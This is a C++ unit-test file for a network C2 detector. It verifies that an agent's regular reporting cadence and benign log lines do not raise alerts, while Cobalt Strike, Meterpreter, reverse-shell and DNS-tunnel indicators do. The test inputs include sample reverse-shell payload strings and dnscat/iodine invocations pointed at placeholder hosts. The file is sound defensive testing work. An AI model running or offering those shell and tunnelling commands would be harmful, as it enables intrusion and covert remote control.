// C2 false-positive regressions. Every case runs the shipped defaults through
// TrafficClassifier::classify, the same entry point process_report uses.
// BeaconingScorer is covered here because observe() used to feed it the
// agent's report gap.
#include "test_util.h"
#include "traffic_classifier.h"
#include "ml_anomaly.h"

#include <cstdint>
#include <random>
#include <string>
#include <vector>

static int count_sub(const std::vector<ThreatDetection>& v, const std::string& sub) {
    int n = 0;
    for (const auto& t : v) if (t.sub_type == sub) ++n;
    return n;
}

static int count_category(const std::vector<ThreatDetection>& v, const std::string& cat) {
    int n = 0;
    for (const auto& t : v) if (t.category == cat) ++n;
    return n;
}

static bool has_sub(const std::vector<ThreatDetection>& v, const std::string& sub) {
    return count_sub(v, sub) > 0;
}

static const ThreatDetection* find_sub(const std::vector<ThreatDetection>& v, const std::string& sub) {
    for (const auto& t : v) if (t.sub_type == sub) return &t;
    return nullptr;
}

static std::vector<ThreatDetection> classify_log(TrafficClassifier& cls, int32_t dev,
                                                  int64_t ts, const std::string& log) {
    return cls.classify(dev, ts, "192.0.2.10", 1000, 1000, 4.0, 30.0, log, {});
}

static std::vector<ThreatDetection> classify_fresh(const std::string& log) {
    ClassifierConfig cc;
    BaselineTracker::Config bc;
    TrafficClassifier cls(cc, bc);
    return classify_log(cls, 1, 1000, log);
}

static void print_detections(const char* what, const std::vector<ThreatDetection>& v) {
    for (const auto& t : v)
        std::printf("    %s: %s/%s %s | %s\n", what, t.category.c_str(), t.sub_type.c_str(),
                    t.severity.c_str(), t.description.c_str());
}

// The agent reports from a fixed 2000 ms sleep (CLIENT_SLEEP_MS) plus a few
// milliseconds of collection work, with a longer cycle when the periodic
// scans run. That regularity belongs to the agent, not to anything the host
// does on the network.
static void agent_report_cadence_is_not_a_beacon() {
    ClassifierConfig cc;
    BaselineTracker::Config bc;
    TrafficClassifier cls(cc, bc);

    std::mt19937 rng(7);
    std::uniform_real_distribution<double> work_ms(2.0, 8.0);
    std::uniform_real_distribution<double> scan_ms(30.0, 90.0);
    std::uniform_int_distribution<int> traffic(20000, 60000);

    int64_t ts = 1800000000000LL;
    uint64_t in = 0, out = 0;
    int periodic = 0;
    int c2 = 0;
    for (int i = 0; i < 300; ++i) {
        double dt = 2000.0 + work_ms(rng) + ((i % 30 == 29) ? scan_ms(rng) : 0.0);
        ts += static_cast<int64_t>(dt);
        in += static_cast<uint64_t>(traffic(rng));
        out += static_cast<uint64_t>(traffic(rng));
        auto threats = cls.classify(7001, ts, "192.0.2.2", in, out, 4.0, 35.0, "", {});
        periodic += count_sub(threats, "c2_periodic_beacon");
        c2 += count_category(threats, "c2_beaconing");
    }
    std::printf("    c2_periodic_beacon over 300 agent reports: %d (any c2: %d)\n", periodic, c2);
    CHECK(periodic == 0);
    CHECK(c2 == 0);
}

static void benign_lines_do_not_alert() {
    const char* lines[] = {
        "Started Reverse DNS lookup helper for user shell session",
        "IN TYPE65",
        "prototype655",
        "check-in interval changed",
        "callback interval 300 seconds",
    };
    for (const char* line : lines) {
        auto t = classify_fresh(line);
        if (!t.empty()) {
            std::printf("    benign line alerted: %s\n", line);
            print_detections("  ", t);
        }
        CHECK(t.empty());
    }
}

static void real_c2_signatures_still_alert() {
    auto cs = classify_fresh(
        "MsMpEng: Threat Backdoor:Win64/CobaltStrike.NP!dha detected in C:\\Users\\Public\\beacon.dll\n");
    const ThreatDetection* cobalt = find_sub(cs, "c2_known_framework");
    CHECK(cobalt != nullptr);
    CHECK(cobalt && cobalt->severity == "critical");

    auto msf = classify_fresh(
        "MsMpEng: Threat Trojan:Win64/Meterpreter.E detected in C:\\Windows\\Temp\\svch0st.exe\n");
    const ThreatDetection* meter = find_sub(msf, "c2_known_framework");
    CHECK(meter != nullptr);
    CHECK(meter && meter->severity == "critical");

    auto tcp = classify_fresh("payload=windows/meterpreter/reverse_tcp LHOST=203.0.113.7\n");
    CHECK(has_sub(tcp, "c2_known_framework"));
    const ThreatDetection* tcp_hit = find_sub(tcp, "c2_known_framework");
    CHECK(tcp_hit && tcp_hit->severity == "critical");

    auto https = classify_fresh("handler: reverse_https listening on 443\n");
    const ThreatDetection* https_hit = find_sub(https, "c2_known_framework");
    CHECK(https_hit && https_hit->severity == "critical");

    auto shell = classify_fresh("session opened: reverse shell from 203.0.113.8\n");
    const ThreatDetection* shell_hit = find_sub(shell, "c2_known_framework");
    CHECK(shell_hit && shell_hit->severity == "critical");

    auto dns = classify_fresh(
        "sudo: eve : TTY=pts/1 ; PWD=/home/eve ; USER=root ; COMMAND=/home/eve/dnscat --dns server=203.0.113.7\n");
    const ThreatDetection* dnscat = find_sub(dns, "c2_dns_beacon");
    CHECK(dnscat && dnscat->severity == "high");

    auto iodine = classify_fresh("iodine: connected to tunnel.example\n");
    const ThreatDetection* iod = find_sub(iodine, "c2_dns_beacon");
    CHECK(iod && iod->severity == "high");

    // Explicit C2 context still promotes an interval phrase. A bare interval does not.
    auto beacon_sleep = classify_fresh("beacon sleep 60 jitter 10\n");
    const ThreatDetection* http = find_sub(beacon_sleep, "c2_http_beacon");
    CHECK(http && http->severity == "high");
    auto contextual = classify_fresh("c2 callback interval set to 60\n");
    CHECK(has_sub(contextual, "c2_http_beacon"));
}

// The names under which the tools show up in a process list or an alert.
static void tool_names_alert() {
    for (const char* line : {"payload windows/x64/meterpreter/reverse_http\n", "linux/x86/shell_reverse_tcp\n",
                             "rule reverse_tcp_dns stage\n", "HackTool.MeterpreterLoader\n",
                             "reverse tcp shell spawned\n", "a reverse PowerShell was started\n",
                             "alert: ReverseShell detected\n", "python reverse_shell.py 203.0.113.9\n"})
        CHECK(has_sub(classify_fresh(line), "c2_known_framework"));
    for (const char* line : {"iodined -c 10.0.0.1 t.example.org\n", "dns2tcpc started\n",
                             "dns2tcpd -f /etc/dns2tcpd.conf\n", "dnscat2 client started\n"})
        CHECK(has_sub(classify_fresh(line), "c2_dns_beacon"));
    for (const char* line : {"nginx: reverse proxy ready\nsshd: shell opened for alice\n",
                             "named: reverse dns zone loaded, shell access disabled\n",
                             "hostapd: beacon interval 100, sleep mode off\n",
                             "zookeeper: heartbeat ok, ec2 instance i-0abc\n"})
        CHECK(classify_fresh(line).empty());
}

static void repeated_lines_collapse_to_one_alert() {
    ClassifierConfig cc;
    BaselineTracker::Config bc;
    TrafficClassifier cls(cc, bc);
    CHECK(cls.config().c2_alert_cooldown_min == 30);

    const std::string line =
        "MsMpEng: Threat Trojan:Win64/Meterpreter.E detected in C:\\Windows\\Temp\\svch0st.exe\n";
    int stored = 0;
    int64_t ts = 1'700'000'000'000LL;
    for (int i = 0; i < 100; ++i) {
        ts += 2000;
        auto batch = classify_log(cls, 42, ts, line);
        stored += count_sub(batch, "c2_known_framework");
    }
    ThreatDetection held;
    const bool found = cls.c2_stored_alert(42, "c2_known_framework", held);
    std::printf("    stored c2_known_framework rows: %d, repeat_count: %d\n",
                stored, cls.c2_repeat_count(42, "c2_known_framework"));
    CHECK(stored == 1);
    CHECK(found);
    CHECK(held.repeat_count == 100);
    CHECK(cls.c2_repeat_count(42, "c2_known_framework") == 100);
    CHECK(held.severity == "critical");

    // A different device is its own alert. A different sub_type on the same
    // device is its own alert. Cobalt Strike and Meterpreter share
    // c2_known_framework, so a second framework inside the window counts as
    // a repeat of that sub_type rather than a second row.
    auto other = classify_log(cls, 43, ts, line);
    CHECK(count_sub(other, "c2_known_framework") == 1);
    auto dns = classify_log(cls, 42, ts, "dnscat2 client started\n");
    CHECK(count_sub(dns, "c2_dns_beacon") == 1);
    CHECK(cls.c2_repeat_count(42, "c2_dns_beacon") == 1);

    // The window is closed once the first hit is 30 minutes old.
    ts += 30LL * 60LL * 1000LL;
    auto again = classify_log(cls, 42, ts, line);
    CHECK(count_sub(again, "c2_known_framework") == 1);
    CHECK(cls.c2_repeat_count(42, "c2_known_framework") == 1);
}

static void cooldown_is_clamped() {
    ClassifierConfig low;
    low.c2_alert_cooldown_min = 1;
    BaselineTracker::Config bc;
    TrafficClassifier a(low, bc);
    CHECK(a.config().c2_alert_cooldown_min == 15);

    ClassifierConfig high;
    high.c2_alert_cooldown_min = 240;
    TrafficClassifier b(high, bc);
    CHECK(b.config().c2_alert_cooldown_min == 60);
}

// observe() used to ingest interval_ms. A healthy ~2 s cadence, including a
// longer scan cycle, must not produce a beaconing / T1071 finding, and must
// not even be recorded by BeaconingScorer.
static void agent_cadence_does_not_score_as_c2() {
    MlAnomalyDetector::Config cfg;
    cfg.enabled = true;
    cfg.score_threshold = 2.0;       // iforest scores are in [0, 1]
    cfg.critical_threshold = 2.0;
    cfg.warmup_samples = 100000;     // do not train; this test is the scorer
    cfg.beacon_config.min_samples = 12;
    cfg.beacon_config.max_jitter = 0.15;
    cfg.beacon_config.min_autocorr = 0.35;
    MlAnomalyDetector det(cfg);

    std::mt19937 rng(11);
    std::uniform_real_distribution<double> work_ms(2.0, 8.0);
    std::uniform_real_distribution<double> scan_ms(30.0, 90.0);

    int64_t ts = 1'700'000'000'000LL;
    int beacon_hits = 0;
    int t1071 = 0;
    for (int i = 0; i < 300; ++i) {
        double dt = 2000.0 + work_ms(rng) + ((i % 30 == 29) ? scan_ms(rng) : 0.0);
        ts += static_cast<int64_t>(dt);
        AnomalyFeatures f;
        f.cpu_pct = 8.0;
        f.ram_pct = 40.0;
        f.net_in_rate = 20000.0;
        f.net_out_rate = 10000.0;
        f.event_rate = 0.0;
        f.auth_fail_rate = 0.0;
        f.interval_ms = dt;
        for (const auto& finding : det.observe(7001, ts, "192.0.2.2", f)) {
            if (finding.detector == "beaconing") ++beacon_hits;
            if (finding.mitre_id == "T1071") ++t1071;
        }
    }
    std::printf("    BeaconingScorer hits from agent cadence: %d (T1071: %d, tracked: %zu)\n",
                beacon_hits, t1071, det.beacon_tracked_devices());
    CHECK(beacon_hits == 0);
    CHECK(t1071 == 0);
    CHECK(det.beacon_tracked_devices() == 0);

    // The scorer itself still flags a real per-connection series. That path
    // is note_flow_interval, which the agent pipeline does not call.
    MlAnomalyDetector flows(cfg);
    AnomalyFinding out;
    bool fired = false;
    int64_t flow_ts = ts;
    for (int i = 0; i < 24; ++i) {
        const double gap = 10000.0 + static_cast<double>(i) * 100.0;  // ~10 s, low jitter
        flow_ts += static_cast<int64_t>(gap);
        fired = flows.note_flow_interval(9, flow_ts, "203.0.113.9", gap, out) || fired;
    }
    CHECK(fired);
    CHECK(out.detector == "beaconing");
    CHECK(out.mitre_id == "T1071");
    CHECK(flows.beacon_tracked_devices() == 1);
}

int main() {
    std::printf("test_traffic_classifier\n");
    agent_report_cadence_is_not_a_beacon();
    benign_lines_do_not_alert();
    real_c2_signatures_still_alert();
    tool_names_alert();
    repeated_lines_collapse_to_one_alert();
    cooldown_is_clamped();
    agent_cadence_does_not_score_as_c2();
    TEST_MAIN_RETURN();
}
